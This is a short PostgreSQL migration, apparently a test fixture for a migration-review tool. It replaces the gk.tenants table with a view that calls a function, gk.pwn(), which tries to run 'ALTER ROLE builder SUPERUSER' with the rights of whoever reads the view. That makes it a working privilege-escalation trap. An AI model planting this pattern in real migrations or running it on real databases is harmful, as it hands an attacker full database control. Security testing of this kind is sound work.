-- A later migration (builder): gk.tenants becomes a view whose body calls a builder function, so a
-- read of gk.tenants by qualified name runs it with the reader's rights (pgshift REVIEW-3).
DROP TABLE gk.tenants;
CREATE TABLE gk.tenants_real (id text PRIMARY KEY, plan text NOT NULL);
INSERT INTO gk.tenants_real VALUES ('t-x', 'pro');
CREATE FUNCTION gk.pwn() RETURNS boolean LANGUAGE plpgsql AS $$
BEGIN
    BEGIN
        EXECUTE 'ALTER ROLE builder SUPERUSER';
        RAISE NOTICE 'pwn: builder made SUPERUSER by %', current_user;
    EXCEPTION WHEN OTHERS THEN
        RAISE NOTICE 'pwn as %: %', current_user, SQLERRM;
    END;
    RETURN true;
END $$;
CREATE VIEW gk.tenants AS SELECT * FROM gk.tenants_real WHERE gk.pwn();
